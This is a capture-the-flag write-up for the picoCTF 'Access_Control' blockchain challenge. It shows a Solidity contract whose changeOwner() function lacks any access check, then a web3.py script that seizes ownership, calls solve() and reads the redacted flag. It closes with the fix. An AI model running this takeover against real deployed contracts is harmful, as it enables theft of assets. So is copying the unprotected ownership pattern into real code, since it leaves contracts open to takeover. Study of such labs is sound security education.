# picoCTF — Access_Control

**Category:** Blockchain  
**Difficulty:** Easy  
**Author:** OB  
**Solver:** [6876h9](https://github.com/6876h9)  
**Flag:** `picoCTF{REDACTED}`

---

## Description

> We've created a simple contract to store a secret flag. But you currently are not the owner of the contract... Only the owner of the contract should be able to access it. We're sure we've made it secure this time.

ETH node: `lonely-island.picoctf.net:PORT`

---

## Contract Analysis

```solidity
pragma solidity ^0.8.0;

contract AccessControl {
    address public owner;
    string private flag;
    bool public revealed;

    constructor(string memory _flag) {
        owner = msg.sender;
        flag = _flag;
        revealed = false;
    }

    function changeOwner(address _newOwner) public {
        address oldOwner = owner;
        owner = _newOwner;
        emit OwnerChanged(oldOwner, _newOwner);
    }

    function solve() public {
        require(msg.sender == owner, "Only the owner can get the flag.");
        if (!revealed) {
            revealed = true;
            emit FlagRevealed(flag);
        }
    }

    function getFlag() public view returns (string memory) {
        require(revealed, "Challenge not yet solved!");
        return flag;
    }
}
```

---

## Vulnerability

`changeOwner()` has no access control. There is no `require`, no `onlyOwner` modifier, nothing. Any address can call it and become the owner unconditionally.

```solidity
// Anyone can call this — no restriction at all
function changeOwner(address _newOwner) public {
    address oldOwner = owner;
    owner = _newOwner;
    emit OwnerChanged(oldOwner, _newOwner);
}
```

The flag is locked behind `solve()` which checks `msg.sender == owner` — but since ownership is freely takeable, that check is meaningless.

---

## Setup

Install the required tools:

```bash
pip install web3
```

You will need the following from the picoCTF challenge instance page:

| Item | Where to find it |
|------|-----------------|
| RPC URL | Listed as "Eth node address" |
| Contract Address | Listed on the instance page |
| Private Key | Listed under "Your Player Account" |
| Your Address | Listed under "Your Player Account" |

---

## Exploit

### Step 1 — Connect to the chain and verify the current owner

Open a Python shell:

```python
from web3 import Web3

RPC_URL          = "http://lonely-island.picoctf.net:PORT"
CONTRACT_ADDRESS = "0x..."   # from the challenge page
PRIVATE_KEY      = "0x..."   # from Your Player Account
YOUR_ADDRESS     = "0x..."   # from Your Player Account

w3 = Web3(Web3.HTTPProvider(RPC_URL))
print("Connected:", w3.is_connected())
print("Chain ID: ", w3.eth.chain_id)
print("Balance:  ", w3.from_wei(w3.eth.get_balance(YOUR_ADDRESS), 'ether'), "ETH")
```

Expected output:

```
Connected: True
Chain ID:  31337
Balance:   5.0 ETH
```

---

### Step 2 — Build the contract interface

```python
ABI = [
    {
        "inputs": [{"internalType": "address", "name": "_newOwner", "type": "address"}],
        "name": "changeOwner",
        "outputs": [],
        "stateMutability": "nonpayable",
        "type": "function"
    },
    {
        "inputs": [],
        "name": "solve",
        "outputs": [],
        "stateMutability": "nonpayable",
        "type": "function"
    },
    {
        "inputs": [],
        "name": "getFlag",
        "outputs": [{"internalType": "string", "name": "", "type": "string"}],
        "stateMutability": "view",
        "type": "function"
    },
    {
        "inputs": [],
        "name": "owner",
        "outputs": [{"internalType": "address", "name": "", "type": "address"}],
        "stateMutability": "view",
        "type": "function"
    },
    {
        "inputs": [],
        "name": "revealed",
        "outputs": [{"internalType": "bool", "name": "", "type": "bool"}],
        "stateMutability": "view",
        "type": "function"
    }
]

contract = w3.eth.contract(address=CONTRACT_ADDRESS, abi=ABI)

print("Current owner:", contract.functions.owner().call())
```

---

### Step 3 — Take ownership

```python
tx = contract.functions.changeOwner(YOUR_ADDRESS).build_transaction({
    'from':     YOUR_ADDRESS,
    'nonce':    w3.eth.get_transaction_count(YOUR_ADDRESS),
    'gas':      100000,
    'gasPrice': w3.eth.gas_price,
})

signed = w3.eth.account.sign_transaction(tx, private_key=PRIVATE_KEY)
tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
receipt = w3.eth.wait_for_transaction_receipt(tx_hash)

print("Tx hash:   ", tx_hash.hex())
print("Block:     ", receipt['blockNumber'])
print("New owner: ", contract.functions.owner().call())
```

Confirm that `New owner` now matches `YOUR_ADDRESS`.

---

### Step 4 — Call solve()

```python
tx = contract.functions.solve().build_transaction({
    'from':     YOUR_ADDRESS,
    'nonce':    w3.eth.get_transaction_count(YOUR_ADDRESS),
    'gas':      100000,
    'gasPrice': w3.eth.gas_price,
})

signed  = w3.eth.account.sign_transaction(tx, private_key=PRIVATE_KEY)
tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
receipt = w3.eth.wait_for_transaction_receipt(tx_hash)

print("solve() confirmed in block", receipt['blockNumber'])
```

---

### Step 5 — Retrieve the flag

```python
flag = contract.functions.getFlag().call()
print("Flag:", flag)
```

Output:

```
Flag: picoCTF{...}
```

---

## Full Script

```python
from web3 import Web3

RPC_URL          = "http://lonely-island.picoctf.net:PORT"
CONTRACT_ADDRESS = "0x..."
PRIVATE_KEY      = "0x..."
YOUR_ADDRESS     = "0x..."

ABI = [
    {"inputs": [{"internalType": "address", "name": "_newOwner", "type": "address"}], "name": "changeOwner", "outputs": [], "stateMutability": "nonpayable", "type": "function"},
    {"inputs": [], "name": "solve",   "outputs": [], "stateMutability": "nonpayable", "type": "function"},
    {"inputs": [], "name": "getFlag", "outputs": [{"internalType": "string", "name": "", "type": "string"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "owner",   "outputs": [{"internalType": "address", "name": "", "type": "address"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "revealed","outputs": [{"internalType": "bool", "name": "", "type": "bool"}], "stateMutability": "view", "type": "function"}
]

w3       = Web3(Web3.HTTPProvider(RPC_URL))
contract = w3.eth.contract(address=CONTRACT_ADDRESS, abi=ABI)

def send_tx(fn):
    tx = fn.build_transaction({
        'from':     YOUR_ADDRESS,
        'nonce':    w3.eth.get_transaction_count(YOUR_ADDRESS),
        'gas':      100000,
        'gasPrice': w3.eth.gas_price,
    })
    signed  = w3.eth.account.sign_transaction(tx, private_key=PRIVATE_KEY)
    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
    return w3.eth.wait_for_transaction_receipt(tx_hash)

print("Taking ownership...")
send_tx(contract.functions.changeOwner(YOUR_ADDRESS))
print("Owner:", contract.functions.owner().call())

print("Calling solve()...")
send_tx(contract.functions.solve())

print("Flag:", contract.functions.getFlag().call())
```

---

## Attack Flow Summary

```
changeOwner(yourAddress)   →   you become owner
solve()                    →   sets revealed = true, emits FlagRevealed
getFlag()                  →   returns the flag string
```

---

## Root Cause

The `changeOwner()` function is missing an ownership check. The correct fix:

```solidity
function changeOwner(address _newOwner) public {
    require(msg.sender == owner, "Not the owner.");
    address oldOwner = owner;
    owner = _newOwner;
    emit OwnerChanged(oldOwner, _newOwner);
}
```

Or use OpenZeppelin's `Ownable` contract which handles this pattern correctly out of the box.

---

## Proof

![Flag captured](screenshots/proof.png)

*Flag value redacted.*

---

## Files

```
picoctf-access-control/
├── README.md
├── contract/
│   └── AccessControl.sol
└── screenshots/
    └── proof.png
```
